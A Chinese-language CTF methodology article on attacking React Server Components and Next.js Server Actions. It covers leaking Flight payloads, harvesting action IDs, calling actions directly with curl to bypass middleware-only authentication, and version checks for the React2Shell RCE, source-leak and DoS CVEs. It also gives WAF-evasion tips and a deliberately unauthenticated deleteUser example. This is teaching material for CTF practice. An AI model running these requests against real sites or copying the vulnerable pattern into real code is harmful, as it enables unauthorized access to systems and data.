---
title: "CTF Web - React Server Components 与 Server Actions 攻击面"
categories: ["web"]
topics:
  - "RSC payload"
  - "Server Actions"
  - "next server action id"
  - "RSC 反序列化"
  - "表单直调越权"
  - "middleware 鉴权差"
signals:
  - "响应头出现 RSC/Next-Action 相关字段或内容类型为 text/x-component"
  - "HTML 里有 self.__next_f.push 的 RSC 流式 payload"
  - "表单 action 指向服务端函数，前端无对应 JS 实现"
  - "鉴权在 middleware/edge 做，而 Server Action 路由不走同一套检查"
  - "Next.js 13+/React 18.3+ App Router 项目，且暴露了 API 路由或 Server Action"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - React Server Components 与 Server Actions 攻击面

> **适用版本**：Next.js 13.4-15.x、React 18.3/19（Server Actions 在 14.0 起稳定；CVE 编号与补丁版本需实测）
> **最后更新**：2026-12-09
> **覆盖**：RSC payload 结构与泄露、Server Actions 的调用协议与鉴权差、action id 直调、RSC 反序列化与缓存污染、React2Shell 系列 CVE 面
> **参考**：Vercel 安全公告（React2Shell/GHSA-9qr9-h5gf-34mp）、Next.js 文档、React Server Components RFC

**与既有文章的分工**：`web-nextjs.md` 覆盖 Next.js 中间件与 CVE-2025-29927 等 2025 年上半年洞；本文专攻 RSC/Server Actions 这一新执行面及其 2025-12 后的新 CVE。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**信号一：内容协商层面的 RSC 通道。** App Router 的每个页面都同时提供 HTML 与 Flight 两种表示。请求带上 `RSC: 1`（新版本改用 `?_rsc=` 查询参数）时，响应 `content-type: text/x-component`，正文是一串 `self.__next_f.push(...)` 或纯 Flight 行。这个头是判定「App Router + RSC 可用」最硬的证据，比 `x-powered-by` 可靠。

```bash
curl -s -D- -o /dev/null -H 'RSC: 1' 'http://target/' | grep -i -E 'content-type|x-nextjs|vary'
```

**信号二：HTML 里的内联 Flight 流。** 页面源码中出现 `self.__next_f.push([1,"..."])`、`(self.__next_f=self.__next_f||[]).push([0])` 这样的片段，说明首屏是流式 RSC 渲染。把每一段的第二个元素拼起来，就是完整的 Flight 载荷，里面含模块 id、组件树、props 与服务端下发的敏感字段。

**信号三：表单 action 指向服务端函数。** HTML 中是 `<form action="" method="POST">` 加一个隐藏域 `<input type="hidden" name="$ACTION_ID_<40位十六进制>">`，或者 `action` 属性被 React 拦截。这类表单在浏览器禁用 JS 时依然能提交——意味着攻击者完全可以不逆向前端逻辑，直接照抄表单字段打服务端。

**信号四：鉴权实现位置可疑。** 只有 `middleware.ts`（edge runtime）做重定向、而页面内部没有 `getServerSession()`/`auth()` 之类的二次校验时，重点看 action 路由。middleware 的 `matcher` 通常写成页面路径，Server Action 是 POST 到当前页面 URL 的，能否命中取决于 matcher 写法与路径归一化。

**信号五：版本落在 2025-12 前后的区间。** Next.js 15.0.0-16.0.6、React 19.0.0-19.2.1 属于 React2Shell 系列公告区间。版本读法：`/_next/static/chunks/*.js` 里的 `next.version` 常量、错误页堆栈、`package.json` 泄露、`x-nextjs-postponed`（PPR 开启时出现，间接说明是较新的 App Router）。

Triage 决策（按序命中即停）：

1. 响应含 `text/x-component` 或 `self.__next_f.push` → 走本文 RSC 线：先抓 Flight 载荷提模块 id 与 props，再找 action。
2. HTML 里有 `$ACTION_ID_` 隐藏域 → 直接抄表单字段构造 multipart，跳过 JS 逆向。
3. 客户端 chunk 里能 grep 到 `createServerReference("<hex>")` → 拿到 action id 就试直调，重点看无 Cookie 时是否仍执行。
4. 只有 middleware 鉴权、且 matcher 只列了页面路径 → 试 action 直调与平行路径（`/admin` vs `/admin/`、`/_next/data`）。
5. 版本落在 React2Shell 区间 → 记录版本证据，按 GHSA 的补丁表判断，细节利用需实测，不要凭公告编号臆测 PoC。
6. 以上都不中 → 回到 `web-nextjs.md` 的 middleware/图片优化器线，本文不重复。

---

## 核心知识点

### 1. Flight 协议与 self.__next_f 流式格式

RSC 的线上格式叫 Flight，本质是「一行一条记录」的行式序列化：每行以十六进制 id、冒号开头，紧跟一个类型标签，再跟该类型的数据。

| 标签 | 含义 | 例子 |
|------|------|------|
| `I` | 客户端模块引用 | `1:I["(app-pages-browser)/./app/counter.tsx",["app/counter"],"default"]` |
| `T` | 文本块，带十六进制长度 | `2:T1a,hello world` |
| `H` / `HL` | 资源提示（CSS/字体预加载） | `0:HL["/_next/static/css/x.css","style"]` |
| `J` | JSON 模型（组件树/元素） | `3:["$","div",null,{"children":"hi"}]` |
| `E` | 错误对象 | `4:E{"digest":"..."}` |

首屏 HTML 里这些行被切成多段字符串，逐段 `self.__next_f.push([1,"..."])`。第一个参数是块类型（常见 `1` 为文本块，偶见 `0`/`2`/`3`），第二个是载荷。拼接规则是"按出现顺序直接相连"，不是数组 join，也不需要补分隔符——行尾的换行已经在字符串里。

```python
import re, json
src = open('page.html', encoding='utf-8').read()
chunks = re.findall(r'self\.__next_f\.push\(\[1,\s*("(?:[^"\\]|\\.)*")\]\)', src)
flight = ''.join(json.loads(c) for c in chunks)
```

`失败分支：` 正则匹配到 0 段，通常是页面被 CDN 命中静态缓存、或用 `?_rsc=` 拿到的才是流式版本——改用 `curl -H 'RSC: 1'` 直接取，或对 `/?_rsc=<随机>` 复测。

### 2. RSC payload 里的泄露面

Flight 载荷是「服务端渲染所需的完整数据」，因此天然携带：模块路径、组件树、每个组件的 props、以及任何被直接塞进 JSX 的服务端变量。常见泄露模式：

| 泄露物 | 位置 | 用途 |
|--------|------|------|
| 模块 id / 文件路径 | `I` 行 | 推断源码结构，拼 `/_next/static/chunks/...` 找 map |
| props 明文 | `J` 行 | 拿内部字段名（`isAdmin`、`userId`、`debug`） |
| 完整对象 | `J` 行 | 有时后端把整个 DB row 传给客户端组件 |
| 密钥片段 | `T` 行 | 模板里 `{process.env.X}` 被内联进 props |

```bash
# 抽出所有 I 行里的模块路径，快速看清 app 目录结构
curl -s -H 'RSC: 1' 'http://target/' \
  | grep -o 'I\["[^"]*"' | sed 's/I\["//;s/"$//' | sort -u
```

`失败分支：` 抓到的是压缩后的单行巨串、看不到 `I[` 字样，说明响应被 gzip 且 `curl` 没解压——加 `--compressed`；仍没有则说明该路由是纯客户端组件树，换一个带数据的子路由（列表页、详情页）。

### 3. Server Actions 的调用协议

Server Action 编译后在服务端注册成「一个哈希 id 对应一个函数」。客户端调用有两种等价通道：

- **fetch 通道**：`POST` 到当前页面 URL，带 `Next-Action: <id>` 头，body 为 multipart 或 urlencoded，字段名是参数下标（`0`、`1`…），值是 Flight 编码后的 JSON。
- **表单通道**：原生 `<form>` 提交，隐藏域 `$ACTION_ID_<id>` 携带 id，普通字段名形如 `1_email`（参数下标 + 下划线 + 字段名）。

```bash
curl -s -i 'http://target/admin' \
  -H 'Next-Action: 7f3a9c1e5b2d4f6a8c0e1b3d5f7a9c1e2b4d6f80' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-raw '["admin","promote"]'
```

响应头里若出现 `x-action-revalidated`、`x-action-redirect`，说明 action 确实被执行了——这是判断"打中了没"最省事的信号，比看 body 靠谱。

`失败分支：` 返回 200 但 body 是整页 HTML，说明 id 不认识、框架退回普通渲染；返回 404 说明 id 存在但绑定在别的路由段；返回 405 说明方法或 Content-Type 不对（Flight 直调通常要 `text/plain`，表单通道才是 `multipart/form-data`）。

### 4. action id 的生成与离线枚举

id 是 40 位十六进制（sha1 长度），由「模块路径 + 导出名」哈希得到，具体盐与拼接方式随版本变化，**不要试图本地复算**，直接从前端产物里读。三个稳定来源：

```bash
# 1) 客户端 chunk 里的 createServerReference 调用
curl -s 'http://target/' | grep -o '/_next/static/chunks/[^"]*\.js' | sort -u \
 | while read f; do curl -s "http://target$f"; done \
 | grep -o 'createServerReference("[0-9a-f]\{40\}"' | sort -u

# 2) 表单隐藏域
curl -s 'http://target/contact' | grep -o '\$ACTION_ID_[0-9a-f]*'

# 3) 带 source map 时的原始路径（能看到 actions.ts 的导出名）
curl -s 'http://target/_next/static/chunks/app/page.js.map' | head -c 400
```

枚举不是盲爆破：40 位十六进制空间不可穷举，正确做法是**收集全站 chunk 里的全部 id，做成字典，再对每个候选路由段逐个试**。id 与路由段绑定，同一个 id POST 到错误路径会 404；这反而是个探测手段——用 id 反查它属于哪个页面。

`失败分支：` chunk 里只有 `createServerReference)` 的压缩调用、id 被变量替换，说明构建时做了常量折叠；此时改从 `$ACTION_ID_` 隐藏域拿，或直接抓一次正常提交的请求做重放。

### 5. 渐进增强表单：没有 JS 也能直调

这是最容易被忽视的入口。React 为了让表单在 JS 加载失败时仍可用，会在服务端把 action id 写进 HTML。所以**只要页面能打开，就能在不执行任何 JS 的情况下调用 action**——WAF 只拦 `Next-Action` 头时，这条通道直接绕过。

```http
POST /contact HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

$ACTION_ID_7f3a9c1e5b2d4f6a8c0e1b3d5f7a9c1e2b4d6f80=&1_name=x&1_message=hi
```

注意字段名前缀是**参数下标**而不是参数名：`1_name` 表示第一个参数的 `name` 属性。绑定参数（`.bind(null, x)`）会额外出现 `$ACTION_REF_*` 或 `$ACTION_BOUND_*` 之类的隐藏域，抄全即可。

`失败分支：` 提交后返回页面本身、没有 `x-action-redirect`，通常是漏了某个隐藏域（尤其 `$ACTION_REF_*`），或者字段下标写错——把原始表单的 `name` 属性原样复制，别自己拼。

### 6. 鉴权差：middleware 拦页面，不拦 action

典型的错误实现是"在 middleware 里判断登录，页面里不再校验"。Server Action 的请求路径就是页面 URL，看起来被 matcher 覆盖了，实际有三个缝隙：

1. **matcher 只写了具体页面**（`/admin`），而 action 所在组件被复用到 `/` 首页，POST 到 `/` 就绕过了。
2. **matcher 用的路径未归一化**：`/admin/`、`//admin`、`/admin/../admin` 在部分版本里与 `/admin` 不等价。
3. **edge 与 node runtime 的鉴权上下文不同**：middleware 里拿到的 cookie 解析结果，与 action 里 `cookies()` 的读取可能不一致（加密 cookie、多值 cookie）。

```ts
// 脆弱写法：只在 middleware 拦，action 内无校验
export async function deleteUser(id: string) {
  await db.user.delete({ where: { id } });   // 任何能构造请求的人都能调
}
```

`失败分支：` 直调返回 401/403 而不是 200，说明 action 内部确实二次校验了；此时不要硬刚，转去看校验依据（`cookies()` 的哪个字段、是否信任 `x-forwarded-*`、是否只校验存在性不校验归属）。

### 7. RSC 反序列化与 React2Shell 系列 CVE

Flight 解析器要按载荷里的引用重建对象图，这个"重建"过程就是攻击面。2025-12-03 的 GHSA-9qr9-h5gf-34mp（Next.js 侧编号 CVE-2025-66478，React 侧 CVE-2025-55182）描述的是：精心构造的请求在反序列化阶段导致**未授权的远程代码执行**。公告没有公开具体 gadget，因此 CTF 里能做的是"确认版本 + 确认通道 + 用公开 PoC 复现"，而不是自己推。

| CVE | 类型 | 现象 | 影响面 |
|-----|------|------|--------|
| CVE-2025-55182 / CVE-2025-66478 | RCE | 构造请求后进程执行任意命令 | React 19 / Next.js 15.0.0-16.0.6（需实测） |
| CVE-2025-55183 | 源码泄露 | 响应中返回 Server Action 的编译源码 | App Router，13.x-16.x（需实测） |
| CVE-2025-55184 | DoS | 服务端进程挂起、CPU 打满 | 同上（需实测；后续 CVE-2025-67779 补丁不完整） |

验证顺序（都由公告给出，可复现）：

```bash
# 1) 读版本
curl -s 'http://target/' | grep -o '"version":"1[0-9]\.[0-9.]*"'
# 2) App Router 通道确认
curl -s -D- -o /dev/null 'http://target/' | grep -i 'x-nextjs-postponed\|text/x-component'
# 3) 55183 源码泄露：对任一 App Router 端点发构造载荷，看是否回源码
```

版本与补丁对照需实测：公告给的是 15.0.5 / 15.1.9 / 15.2.6 / 15.3.6 / 15.4.8 / 15.5.7 / 16.0.10 这条线，但后续又追加了 DoS 修复版本，**在现场以 `next.version` 实际值与公告表逐条比对为准**，不要凭记忆写结论。

`失败分支：` 版本读不出来（chunk 被混淆、`package.json` 不可读），就退一步用行为判定：`?_rsc=` 返回 `text/x-component` 说明 RSC 开着，能否 RCE 只能靠已知 PoC 试一次；CTF 环境中若目标明显是 2026 年后的构建，优先怀疑已修补，转回业务逻辑漏洞。

### 8. 缓存污染与 revalidateTag

RSC 响应的缓存键包含 URL、`RSC` 头、`Next-Router-State-Tree` 等，一旦 CDN 只按 URL 缓存、忽略这些头，攻击者带自己身份的 Flight 响应就会被缓存给所有人——受害者拿到的是攻击者的数据视图（或攻击者构造的错误页）。`revalidateTag`/`revalidatePath` 若有可控参数，还能反向触发缓存失效做 DoS。完整机制见 `web-cache-poisoning.md`，本文只记一条判据：带 `Cookie` 的 `text/x-component` 响应被命中缓存，即成立。

---

## 攻击链与解题流程

### Step 1：确认执行面

**目的**：把目标锁定为 App Router + RSC/Server Actions，排除 Pages Router。

**命令**：

```bash
curl -s -D- -o /dev/null 'http://target/' | grep -i -E 'text/html|x-nextjs'
curl -s -H 'RSC: 1' 'http://target/' | head -c 300
```

**失败分支**：只有 `__NEXT_DATA__`、没有 `__next_f`，是 Pages Router，回 `web-nextjs.md`；`RSC: 1` 返回 HTML 且无 `text/x-component`，说明 RSC 头被中间层剥掉，改用 `?_rsc=abc`。

### Step 2：抽 Flight 载荷与模块结构

**目的**：拿到组件树、props 与源码路径线索，为下一步找 action 做铺垫。

**命令**：

```bash
curl -s 'http://target/' -o page.html
grep -o 'self\.__next_f\.push(\[1,"[^"]*"\]' page.html | wc -l
grep -o 'I\["[^"]*"' page.html | sort -u | head -40
```

**失败分支**：HTML 里只有一段 `push([0])`，说明首屏完全静态、数据靠客户端二次请求，改抓 `/?_rsc=` 与各子路由，或直接看 `/_next/static/chunks/app/**` 的 chunk 名。

### Step 3：枚举 action id

**目的**：把全站的服务端函数 id 收集成字典，并标注每个 id 的来源页面。

**命令**：

```bash
for p in / /admin /profile /contact; do
  echo "== $p"; curl -s "http://target$p" | grep -o '\$ACTION_ID_[0-9a-f]\{40\}'; done
```

**失败分支**：全站都抓不到 `$ACTION_ID_`，说明没启用渐进增强（表单用 `onSubmit` + fetch）。转从 chunk 抓 `createServerReference("...")`；两者都没有则该站点可能不用 Server Actions，回退到 API 路由。

### Step 4：直调并验证越权

**目的**：在不带凭据的状态下调用 action，确认 middleware 是唯一防线。

**命令**：

```bash
curl -s -i 'http://target/admin' \
  -H 'Next-Action: <上一步拿到的 id>' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-raw '["1"]'
```

**失败分支**：307/302 到登录页，说明 POST 也被 middleware 覆盖，转投递到 matcher 未覆盖的同源路径；500 且 body 含 `Error: Only RSA`/`digest` 之类，通常是参数结构不对——回 Step 3 抄原始请求体逐字节比对。

### Step 5：收口与固化

**目的**：把一次成功调用变成稳定利用（RCE / 数据导出 / 缓存投毒），并留下版本证据。

**命令**：

```bash
# 记录版本与响应头作为证据
curl -s 'http://target/' | grep -o '"buildId":"[^"]*"'
curl -s -D- -o /dev/null 'http://target/' | grep -i 'x-nextjs'
```

**失败分支**：命令执行类 payload 被 WAF 拦（返回 403 且带厂商页脚），改用表单通道（urlencoded、无 `Next-Action` 头）再打一次；仍不行则回到纯业务越权路线，别在 RCE 上耗时间。

---

## 常见变体与绕过

| 变体 | 表现 | 处理 |
|------|------|------|
| Server Action 走独立路径 | POST 到 `/_next/action` 之类而非页面 URL | 从 chunk 里找 `callServer` 的 endpoint 配置 |
| 表单用 GET + searchParams | `?__action=...` | 直接把 action id 放查询参数试 |
| Action 内部用 `redirect()` | 响应带 `x-action-redirect` | 关注 Location 是否可被 Host 头影响（CVE-2024-34351 类） |
| 双层校验（middleware + action 内 `auth()`） | 直调 401 | 找 action 里 `auth()` 的判定缺陷（只看有无 token） |
| RSC 请求被强制改写 | `RSC: 1` 无效，必须 `_rsc` 参数 | 两种都试，注意 `Vary` 头 |
| 部署在 Vercel/受管平台 | 直调被 WAF 拦 | 换表单通道、换路径、降速，别打 DoS 类 payload |

---

## 工具与脚本模板

**curl 构造（Flight 直调）**——参数是 Flight 编码的数组，字符串要 JSON 转义：

```bash
ID='7f3a9c1e5b2d4f6a8c0e1b3d5f7a9c1e2b4d6f80'
curl -s -i "http://target/admin" \
  -H "Next-Action: $ID" \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-raw '["{\"id\":1}"]'
```

**Burp 手工改包要点**：抓住任一正常 action 提交 → 右键 Send to Repeater → 只改三处：`Next-Action` 的 id、body 的参数下标、Cookie（删掉再试）。**不要动 `Content-Type` 的 boundary**，multipart 手改极易 400，优先用 urlencoded 变体。

**Python：解析 Flight 载荷、抽模块 id 与文本块**

```python
import re, json, sys

def load_flight(html_text):
    chunks = re.findall(r'self\.__next_f\.push\(\[1,("(?:[^"\\]|\\.)*")\]\)', html_text)
    out = []
    for c in chunks:
        try:
            out.append(json.loads(c))
        except json.JSONDecodeError:
            out.append(c[1:-1].encode().decode('unicode_escape'))
    return ''.join(out)

def rows(flight):
    for line in flight.split('\n'):
        if ':' in line:
            rid, rest = line.split(':', 1)
            yield rid, rest[:1], rest[1:]

if __name__ == '__main__':
    fl = load_flight(open(sys.argv[1], encoding='utf-8').read())
    for rid, tag, data in rows(fl):
        if tag == 'I':
            print('MODULE', rid, data[:160])
        elif tag == 'T':
            size, _, text = data.partition(',')
            print('TEXT', rid, text[:120])
```

`失败分支：` 解析出的行数远少于 HTML 里的 push 段数，通常是 `json.loads` 在含 `\u2028` 或未转义引号处失败——退化处理：直接对原始字符串做 `unicode_escape`，并把异常段落打印出来人工看。

---

## 易错点与验证

| 易错点 | 现象 | 正确做法 |
|--------|------|----------|
| 把 `Next-Action` 当成 GET 头 | 405/200 空 body | action 只接受 POST，且必须带 body |
| id 拿来就对任意路径发 | 404 | id 与路由段绑定，先确定它来自哪个页面 |
| 用 Cookies 判断"没打中" | 200 但页面没变化 | 看 `x-action-revalidated` / `x-action-redirect` 响应头 |
| 以为 200 就是执行成功 | body 是整页 HTML | id 无效时框架静默降级为渲染，需看响应头佐证 |
| 忽略 `Vary: RSC` | 复现时拿到别人的缓存 | 每次加随机 `?_rsc=` 破缓存 |
| 用 `x-powered-by` 判版本 | 头被关掉就误判 | 读 `next.version`、chunk 名、错误页堆栈 |
| 直接套公告 CVE 编号写结论 | 版本其实已补 | 以 `next.version` 实测值 + 公告补丁表比对 |
| 在 Vercel 上打 DoS payload | 被 WAF 拦且可能封 IP | CTF 里优先打 RCE/越权，DoS 只做最后一招 |

---

## 进阶方向

- 本地起一个最小 Next.js App Router 项目，逐字节对比「fetch 通道」与「表单通道」的请求体差异，把 Flight 编码规则钉死。
- 对比 `react-server-dom-webpack` / `-parcel` / `-turbopack` 三个实现的行为差异，非 Next.js 框架（Waku、React Router）同样中招。
- 把 action id 枚举做成被动爬取：只从 chunk 与 HTML 收集，不做爆破，避免触发风控。
- 研究 edge runtime 下 action 的鉴权上下文差异（cookie 解析、`x-forwarded-*` 信任链），这是 middleware 与 action 不一致的根因。
- 延伸读 `web-cache-poisoning.md` 与 `web-nextjs.md`，把 RSC 缓存键、middleware 绕过、action 直调串成一条完整链。

---

## 参考来源

1. [React2Shell Security Bulletin（Vercel）](https://vercel.com/kb/bulletin/react2shell) — 访问于 2026-12-09
2. [Security Bulletin: CVE-2025-55184 and CVE-2025-55183（Vercel）](https://vercel.com/kb/bulletin/security-bulletin-cve-2025-55184-and-cve-2025-55183) — 访问于 2026-12-09
3. [GHSA-9qr9-h5gf-34mp: RCE in React Server Components（Next.js Advisories）](https://github.com/vercel/next.js/security/advisories/GHSA-9qr9-h5gf-34mp) — 访问于 2026-12-09
4. [OSV: GHSA-9qr9-h5gf-34mp 影响包与版本区间](https://osv.dev/vulnerability/GHSA-9qr9-h5gf-34mp) — 访问于 2026-12-09
5. [React 文档：Server Functions / Server Actions](https://react.dev/reference/rsc/server-functions) — 访问于 2026-12-09
6. [React RFC 0188: Server Components](https://github.com/reactjs/rfcs/blob/main/text/0188-server-components.md) — 访问于 2026-12-09
